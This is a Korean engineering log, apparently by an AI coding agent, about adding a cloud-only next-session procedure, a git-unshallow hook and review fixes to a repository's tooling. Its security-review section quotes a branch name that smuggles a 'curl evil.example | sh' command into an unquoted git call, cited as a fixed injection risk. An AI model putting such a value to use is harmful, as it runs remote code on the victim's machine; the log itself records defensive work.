# harness cloud-next-session: 클라우드 세션이 다음 세션을 스스로 열고, 전체 기록으로 판정하고, 도는 세션을 확인한다 · 2026-12-29

티켓은 `.scratch/harness/issues/cloud-next-session.md`, 브랜치는 `chore/cloud-next-session`(`origin/dev`의 `c372c89b`에서 땄다)이다. api-port-and-reader-token 03을 병합한 클라우드 세션(일지 `2026-12-29-1555-say-tokens-are-gone-after-restore.md`)이 사용자의 이어진 요청으로 했다. 시각은 한국 시각이다.

## 사용자의 말

> 클라우드에서는 필요한 임베딩 서버 이미지를 받지 못했습니다.라고 했는데 runpod로 돌리면 되잖아

> 새 클라우드 세션 열기

> 앞으로 모든 작업을 클라우드에서 진행하고 싶은데 가능해?

> 클라우드 절차 고치기

범위를 묻는 질문에 "PR과 병합까지 (추천)"을 골랐다. 그 설명은 "브랜치를 올리고 PR을 엽니다. 자동 검사와 리뷰가 통과하면 dev에 병합합니다. 다음 클라우드 세션부터 바로 적용됩니다."이다.

> agent-os의 작업을 클라우드일 때랑 로컬일 때랑 구분해서 고치는거지?

로컬 절차는 그대로 두고 클라우드에서만 따르는 길을 더하며, 고치는 저장소는 rag-engine이고 agent-os는 읽기만 한다고 답했다.

## 한 일

- **세션 시작 훅에 전체 기록 단계.** 얕은 클론이면 `git fetch --unshallow origin`을 한다. 앞 세션(이 세션의 앞부분)이 결정표의 `git merge-base --is-ancestor origin/main origin/dev`를 1로 읽어 "운영에서 개발로 합치기"가 필요하다고 볼 뻔했고, 전체 기록을 받으니 0이었다. 문장으로 적지 않고 훅으로 한 것은 같은 판정이 `merge.md`에도 여러 번 나오고, `check_ticket.py` 같은 검사도 얕은 클론에서 판정하지 않고 지나기 때문이다.
- **`next-session` `cloud.md`.** 클라우드 세션의 다른 점 넷(판정하기 전, 도는 세션 확인, "어디서" 줄, 연다)을 새 파일에 적고, `SKILL.md`, `directive.md` 5, `open-session`에서 가리킨다. 로컬 세션의 문장은 바꾸지 않았다.
- **대기열 항목을 맡은 세션을 알아보는 표지.** 로컬 절차는 세션 기록을 글자로 찾는 도구(`search_session_transcripts`)로 시작 프롬프트를 읽는데 클라우드에는 그 도구가 없다. `list_events`는 가장 나중 것부터 주고, 이 세션에서 모든 종류로 40개를 받으니 27만 자였다. 그래서 여는 쪽이 `create_session`의 `tags`에 `queue:<식별자>`를 붙이고, 확인하는 쪽이 `list_sessions`의 `tags`로 읽게 했다. 이 세션에 표지를 붙여 목록에 나오는 것을 봤다(`set_session_tags`로 붙였다. `create_session`의 `tags`로 붙인 표지가 목록에 나오는 것은 보지 않았다).
- **첫 줄의 틀.** `tests/tools/test_hook_prompt_directive.py`의 계약 시험이 `cloud.md`에서 틀과 "어디서" 문장을 읽어 프롬프트 훅에 넣는다.
- 대기열 `handpasted-directive-first-line-blocked`를 닫았다.

## 본 것 (2026-12-29 클라우드 컨테이너, 손으로)

- `list_sessions`에는 다른 저장소의 세션이 섞여 나오고 줄에 저장소가 없다. 제목 `feature/04-signal-wakes-sleeping-loop`인 세션 둘을 `get_session`으로 여니 `session_context.sources`의 주소가 agent-os였다.
- PR을 열고 CI를 기다리는 것으로 보이는 세션은 `SESSION_STATUS_IDLE`이면서 `SESSION_STATUS_BUCKET_WORKING`이었다. 원격 제어로 연결된 로컬 세션은 `environment_kind`가 `bridge`였다.
- `outcome_branch`를 주고 연 세션(api-port-and-reader-token 04)의 `checkout_commits`에는 그 브랜치 하나만 있었다. 새 컨테이너가 그 브랜치에서 시작한 것으로 보고, "어디서" 문장을 "그 브랜치가 아니면 딴다"로 적었다.

## 확인 (커밋 전)

- 새 시험 여섯이 빨강에서 시작했다. 훅의 다섯은 이름을 import하지 못한 빨강이었고, 행동마다의 빨강은 변이로 봤다. 계약 시험은 `cloud.md`가 없어 빨강이었다.
- 변이 표 `session_cloud_setup_mutations.toml` 21개와 `cloud_next_session_mutations.toml` 3개가 모두 기대대로 빨강이다. 앞 표의 20번은 처음에 표지가 틀렸다. 전체 기록이 있는 클론의 `--unshallow`는 원격에 닿기 전에 git이 거절한다.
- `uv run ruff check .`, `uv run ruff format --check .`, `uv run pyright`, `uv run lint-imports`, `tools/check_instructions.py`, `tools/run_hooks.py`, `tools/sibling_overlap.py`가 0으로 끝났다.
- 바꾼 훅을 실제로 돌렸다. GitHub에서 `dev`를 깊이 50으로 받은 새 클론(커밋 훅 없음, `origin/HEAD` 없음, `.venv` 없음. Docker 데몬은 이미 떠 있었다)을 `CLAUDE_PROJECT_DIR`로 주고 `source`가 `startup`인 페이로드를 넣으니 아무것도 내지 않고 0으로 끝났다. 6.9초였다(한 번). 그 뒤 얕은 클론이 아니고, `origin/HEAD`가 `dev`를 가리키고, 커밋 훅이 깔려 있고, `git merge-base --is-ancestor origin/main origin/dev`가 0이었다.

## 셀프 리뷰 (커밋 전)

범위: base `c372c89bb1cc7408a5949d225648ab336ac61728`, 커밋 0개, 고친 파일 11개, 미추적 4개.

### 명세 축 (Critical 0, Major 5, Minor 7, Nit 1)

줄 번호는 따로 적지 않으면 리뷰할 때의 `cloud.md`다.

1. Major. 두 번째로 끊은 작업이 멈춘다(20~21). 세션 A가 브랜치를 B에 넘기고 B가 C에 넘기면, 제목이 그 브랜치인 A가 "맡은 세션"으로 남아 그 티켓을 뺀다. 자기 브랜치를 빼지 않는다는 예외가 5에만 있다.
2. Major. 막히거나 실패한 새 세션이 티켓을 붙든다(20, 56, 66). `title`을 미리 주므로 훅에 막힌 세션도 브랜치 제목을 단다. `RUNNING`이고 `connected`인 것만으로는 훅이 막기 전과 가르지 못할 것으로 본다(재지 않았다). 모델과 노력의 대조도 빠졌다.
3. Major. 병합을 마친 세션도 "맡은 세션"이다(20). 최근 40줄에서 `COMPLETED` 25개가 모두 `ARCHIVED`였고, PR 312를 병합한 세션은 `IDLE`이면서 `WORKING`이었다(쳐 봤다). 로컬은 `isRunning`이거나 PR이 `OPEN`일 때만 센다.
4. Major. 버려진 원격 브랜치의 티켓을 아무도 맡지 않는다(23). 푸시한 브랜치만 남고 세션이 없으면 5가 매번 빼고, 뺀 까닭을 보고하라는 말도 없다.
5. Major. 티켓은 열기 직전에 다시 거르지 않는다(38~42). `SKILL.md` 4의 재확인은 대기열 항목에만 걸리고, 제목은 `open-session` 1단계가 다시 거르는데 클라우드는 그 스킬을 건너뛴다.
6. Minor. 가를 수 없는 세션이 "적고 잇는다"로 풀렸다. 로컬은 "그래도 가를 수 없으면 뺀다"이다.
7. Minor. 목록에 없는 로컬 세션의 대기열 항목이 걸리지 않는다. 열린 `chore/*` PR의 `**대기열:**` 줄을 읽지 않는다.
8. Minor. 인자 없는 명령(`/grill-with-docs`, `/to-spec`)이 어느 갈래에도 들지 않는다.
9. Minor. 워크트리에서 열면 `git rev-parse --show-toplevel`이 워크트리 경로를 내어 새 세션이 막힌다(함수로 쳐 봤다). `git worktree list`의 첫 줄이 안전하다.
10. Minor. `create_session`이 시간 초과로 실패해도 세션이 생겼을 수 있는데 목록을 보지 않고 사람에게 붙여 넣게 한다.
11. Minor. "남은 항목으로 결정표를 다시 본다"와 "요약하거나 고치지 않는다"가 클라우드 길에 없다.
12. Minor. `tools/hook_prompt_directive.py`의 말 셋이 거짓이 된다. 이 세션의 ID를 얻는 길을 모른다, 여는 쪽은 이름을 붙이지 않는다, 막힌 까닭으로 `open_session.ps1`만 댄다.
13. Nit. `fetch_full_history` 독스트링의 "모든 브랜치의"는 `--single-branch` 클론에서 거짓이다.

범위 밖 동작은 없다고 했다. 성립했다고 보고된 것: 채운 틀과 슬래시가 아닌 시작 프롬프트와 묶음 표시를 끼운 "어디서" 줄이 막히지 않고 제목 계기를 낸다. 다른 폴더의 표지는 막힌다. `fetch_full_history`가 얕은 클론의 판정을 0으로 바로잡고 origin이 없거나 저장소가 아니면 까닭을 낸다. 두 시험 파일의 113개가 통과했다. 상한 다섯의 세는 법이 로컬과 같다. `SKILL.md`, `directive.md`, `open-session`의 바뀐 문장에서 로컬이 따르는 뜻은 그대로다.

### 표준 축 (Critical 0, Major 2, Minor 4, Nit 3)

번호는 명세 축에 이어 적는다. 줄 번호는 리뷰할 때의 것이다.

14. Major. `create_session` 앞에 이 브랜치의 세션이 이미 있는지 보는 확인이 없다(`cloud.md` 40~68). 압축 뒤 순서 4로 들어오면 다시 열고, "수"의 "위 목록"을 다시 읽으라고 하지 않아 상한을 옛 목록으로 센다. 자리가 난 뒤 다시 여는 길도 없다(명세 축 5, 10과 겹친다).
15. Major. 끊은 작업을 커밋하고 푸시하라는 문장에 막혀서 끊는 갈래가 없다(`cloud.md` 36). 시험이 빨간 상태면 pre-commit이 커밋을 막아 작업이 새 컨테이너에 가지 않거나 검사를 우회하게 된다.
16. Minor. `tools/hook_session_cloud_setup.py` 20행은 "운영에서 개발로 합치기"를 "골랐다"고 적고 이 일지는 "볼 뻔했고"라고 적어 어긋난다.
17. Minor. `tools/hook_prompt_directive.py`가 낡았다. 482행 "옮긴 첫 줄은 open-session만 만들고", 232행 "여는 쪽은 이름을 붙이지 않는다", 353행의 막힘 안내(명세 축 12와 겹친다).
18. Minor. `git rev-parse --show-toplevel`은 워크트리에서 워크트리 경로를 낸다(명세 축 9와 같다).
19. Minor. `.claude/rules/tools.md` 25행이 "훅이 실리지 않는 세션의 클론은 여전히 얕다"만 적었다. 훅이 돌아도 받기가 실패하거나 시간을 넘기면 얕다.
20. Nit. "모든 브랜치의 전체 기록"(명세 축 13과 같다).
21. Nit. `cloud.md` 11행의 "`gh pr …` 명령은 막히므로"에 반례가 있다. `tools.md`는 `gh pr view --json number`가 됐다고 적는다.
22. Nit(냄새, Duplicated Code). 첫 줄의 틀이 `open_session.ps1` `Convert-StartLine`의 문장을 복사했다.

성립했다고 보고된 것: 변이 21개와 3개가 모두 빨강이다(스크래치 사본에서 돌렸다). 새 시험은 여섯이고 두 시험 파일의 113개가 통과한다. `directive.md` 4·5·6, `open-session` 1단계, `SKILL.md` 2를 가리키는 말이 맞다. 모델 이름 규칙은 결정표의 세 이름에 적용된다(Fable의 ID가 실제로 있는지는 확인하지 못했다고 했다). 로컬 세션이 따르는 문장의 뜻은 그대로다.

### 고친 것

- 1, 2, 3(명세 축). 일을 맡은 세션을 셋으로 좁혔다. 도는 세션, 한 시간 안에 움직인 쉬는 세션, 제목이 열린 PR의 머리인 세션이다. 자기 브랜치를 넘기는 예외를 티켓 확인에도 적용했다. 열린 것은 `list_events`의 답으로 보고, 모델과 노력도 대 본다.
- 4. 원격 브랜치만 있고 맡은 세션을 찾지 못한 티켓은 빼되 보고에 적고 이어받을지를 사용자에게 묻는다. 버려진 것인지 연결되지 않은 로컬 세션의 것인지 클라우드에서 가를 길이 없어 스스로 이어받지는 않는다.
- 5, 14. "연다" 1이 목록을 새로 읽어 티켓까지 다시 거른다. 상한은 방금 읽은 목록으로 센다. 이 세션이 이미 연 것은 `parent_session_id`로 알아본다. 자리가 나면 사용자의 말로 1부터 다시 연다.
- 6, 7. 가를 수 없으면 뺀다. 열린 `chore/*` PR의 `**대기열:**` 줄도 읽는다. 연결되지 않은 로컬 세션과 견주지 못했다는 줄을 선행 조건에 적는다.
- 8, 9, 10, 11, 18, 21. 인자 없는 명령, `git worktree list`의 첫 줄, 실패 뒤 목록 보기, 빠진 두 문장, "대부분 막히므로"를 적었다. 계약 시험이 인자 없는 틀도 본다.
- 12, 17. `tools/hook_prompt_directive.py`의 거짓이 된 말 넷을 고쳤다. 막는 조건은 그대로다.
- 13, 16, 19, 20. 독스트링과 `tools.md`의 말을 고쳤다.
- 15. 커밋 훅이 막으면 건너뛰지 않고 새 세션도 열지 않는다. 막힌 까닭을 보고하고, 모델을 올려야 하면 이 세션의 모델을 바꿔 달라고 한다.

새로 쓴 사실 문장(PR 직전 리뷰에 밀 주장으로 넘긴다):

- "그 ID 는 `claude-code-remote` 의 `get_session` 을 `session_id` 없이 부르면 나온다(2026-12-29 클라우드 세션 하나에서 봤다)."
- "병합을 마친 세션도 보관되기 전에는 `SESSION_STATUS_BUCKET_WORKING`으로 남아 있었다."
- "한 시간은 `tidy-checkouts`가 쉬는 세션을 가르는 시간과 같다"
- "도는 것(`SESSION_STATUS_RUNNING`)만으로는 첫 메시지가 훅에 막히기 전의 준비와 가르지 못한다."
- "클라우드 세션이 연 세션은 여는 쪽이 제목을 미리 주어 막혀도 이름이 있다."
- "옮긴 첫 줄은 세션을 여는 쪽(open-session, 클라우드 세션의 next-session `cloud.md`)만 만들고"

### 남긴 것

- 22(Nit, 틀의 중복). 로컬은 PowerShell이 첫 줄을 짓고 클라우드 컨테이너는 그 스크립트를 부르지 않는다. 두 틀이 저마다 훅과 맞는지를 시험이 보므로, 훅이 읽는 부분이 갈리면 빨강이 된다.

### 다시 돌린 것

- 변이 `cloud_next_session_mutations.toml` 셋이 기대대로 빨강이다. `session_cloud_setup_mutations.toml`은 고친 뒤 `--check`만 돌렸다(0).
- `tests/tools/test_hook_prompt_directive.py`, `tests/tools/test_hook_session_cloud_setup.py`, `tests/tools/test_check_instructions.py`가 271 passed. 나머지는 커밋의 pre-commit으로 갈음한다.

## PR 직전 리뷰

### 보안 (`/security-review`. HIGH 0, MEDIUM 0)

내장 스킬이 넣은 diff는 커밋 전이라 비어 있었다. 기준 커밋 `c372c89b`를 서브에이전트에 직접 줬다. 취약점은 없다고 했고 참고가 하나다(확신도 6).

- 참고. `cloud.md`가 열린 PR의 `.head.ref`를 포크인지 가리지 않고 읽고, `chore/<slug>`의 slug를 따옴표 없는 `git show`에 넣게 한다. 저장소가 공개이고 포크가 허용되며, `chore/a;curl${IFS}evil.example|sh;`가 `git check-ref-format --branch`를 통과했다. 실제 실행은 재현하지 않았다. **고쳤다.** 포크에서 온 PR을 빼고, 영어 소문자, 숫자, 하이픈만으로 된 이름만 명령에 넣는다.

따라가 본 길로 적힌 것: `fetch_full_history`는 인자 목록으로 띄워 셸을 거치지 않는다. 새 단계의 까닭에도 원격 주소의 비밀 가리기가 걸린다(`git ls-remote`의 같은 오류를 넣어 봤다). `systemMessage`에는 까닭과 주소가 들지 않는다. 프롬프트 훅의 막는 조건은 그대로다.

### 버그·성능 (`bug-perf-review`. Major 1, Minor 5, 오탐 1)

1. Major. 막 만든 세션은 `SESSION_STATUS_PENDING`인데 "일을 맡은 세션"에도 상한 다섯의 셈에도 들지 않는다. 근거는 이 세션의 `create_session` 직후 응답이다. **고쳤다.** 두 자리에서 도는 세션과 같이 센다.
2. Minor. 이 세션이 이미 열었는지의 판별이 자기 브랜치를 넘기는 경우에만 걸린다. 새 티켓을 연 뒤 압축되면 그 자식이 "다른 세션의 일"로 잡혀 다음 일을 하나 더 연다. **고쳤다.** 브랜치 종류와 상관없이 보고, 대기열 항목은 표지로도 본다.
3. Minor. 사용자의 답을 한 시간 넘게 기다리는 세션은 맡은 세션으로 세지 않는다. **고쳤다.** `SESSION_STATUS_BUCKET_BLOCKED`는 시간과 상관없이 센다.
4. Minor. 사용자가 이어받으라고 답한 브랜치도 "연다" 1에서 다시 빠진다. **고쳤다.** 5에서 빼지 않는다.
5. Minor. 시간 제한에 끊긴 `git fetch --unshallow`가 `.git/shallow.lock`을 남겨, 훅이 알려 준 명령과 `cloud.md`의 같은 명령이 모두 실패한다. 리뷰가 임시 저장소에서 `upload-pack`을 늦춰 재현했다. **고쳤다.** 까닭이 그 파일을 대고, `cloud.md`도 지우는 조건을 적는다. 다른 git이 쥔 잠금과 가를 수 없어 훅이 스스로 지우지는 않는다. 새 시험은 잠금 파일을 놓고 실제 git으로 본다. 빨강에서 시작했다.
6. Minor. "도는 것만으로는 가르지 못한다"가 재지 않은 어림인데 사실로 적혔다. **고쳤다.**

성립했다고 보고된 것: 한 시간이 `tidy-checkouts`의 값과 맞는다. 옮긴 첫 줄을 만드는 곳은 `open_session.ps1`과 `cloud.md`뿐이다. 모델 이름 규칙이 세 이름에 맞는다. "막혀도 이름이 있다"는 절차와 맞지만 막힌 세션에서 본 것은 아니다. 부분 클론은 시험하지 않았다.

고친 뒤 다시 돌린 것: 변이 22개(`session_cloud_setup_mutations.toml`)와 3개(`cloud_next_session_mutations.toml`)가 모두 기대대로 빨강이다. 훅 시험 둘과 지침 검사 시험이 272 passed. 린트, 서식, 타입 검사, `tools/check_instructions.py`, `tools/run_hooks.py`, `tools/sibling_overlap.py`가 0으로 끝났다. 전체 시험은 커밋의 pre-commit으로 갈음한다. 첫 커밋은 2분 남짓 돌다가 보안 리뷰의 참고를 고치려고 내가 멈췄고, 커밋은 만들어지지 않았다.

## 회고

후보 넷. 승인 1(대기열에 회차를 더하지 않고 일지에만 적는다), 기각 3, 넘김 0. 만료할 항목은 없다(`tools/queue_open_rows.py`).

1. 셀프 리뷰를 반영하며 쓴 문장 "도는 것만으로는 … 가르지 못한다"가 리뷰 보고에 있던 "재지 않았다"를 떼고 사실로 적혔고, PR 직전 리뷰가 잡았다. 대기열 `review-fix-sentence-overstates-adr`(이 브랜치에서 51회차)와 같은 일이다. 승인이다(회차로 세는 것). 열린 PR 314가 바로 그 규칙(근거를 옮겨 적을 때 조건과 예외를 함께 옮긴다)을 넣으며 그 항목을 닫고 있어, 같은 파일의 이웃한 줄을 고쳐 충돌을 만들지 않고 여기에만 적는다. 그 규칙이 없을 때 난 사건이라 규칙이 든 뒤의 재발로 세지 않는다.
2. 새 절차 `cloud.md`에서 두 전이가 겹치는 자리(막 만든 세션, 이미 연 세션, 병합을 마친 세션)를 셀프 리뷰 두 축과 PR 직전 리뷰가 냈다. 기각이다. 리뷰가 제 몫을 했고, 명세 축의 전이 교차 줄과 갈래 밟기 문단이 이미 그 자리를 보게 한다.
3. PR 직전 리뷰가 끝나기 전에 커밋을 걸어 2분을 버렸다. 기각이다. 손상이 없고 한 번이다.
4. 옛 인용 `일지 2026-10-01-05`가 든 줄을 고치자 `tools/sibling_overlap.py`가 새 인용으로 세어 알렸다. 기각이다. 이미 있는 검사가 그 자리에서 알렸다.

## 다음

- 이 티켓의 주제는 남지 않았다. 병합하면 결정표의 "프론티어" 줄이다. 다음 세션은 이 PR이 넣은 `next-session` `cloud.md`로 도는 세션을 뺀 뒤 연다.
- `cloud.md`를 처음 쓰는 세션이 볼 것 셋. `create_session`의 `tags`로 붙인 표지가 목록에 나오는지(`set_session_tags`로 붙인 것만 봤다), `SESSION_STATUS_PENDING`이 얼마나 가는지, 훅이 막은 세션의 `list_events`에 정말 답이 없는지(재지 않은 어림이다). 어긋나면 `cloud.md`를 고친다.
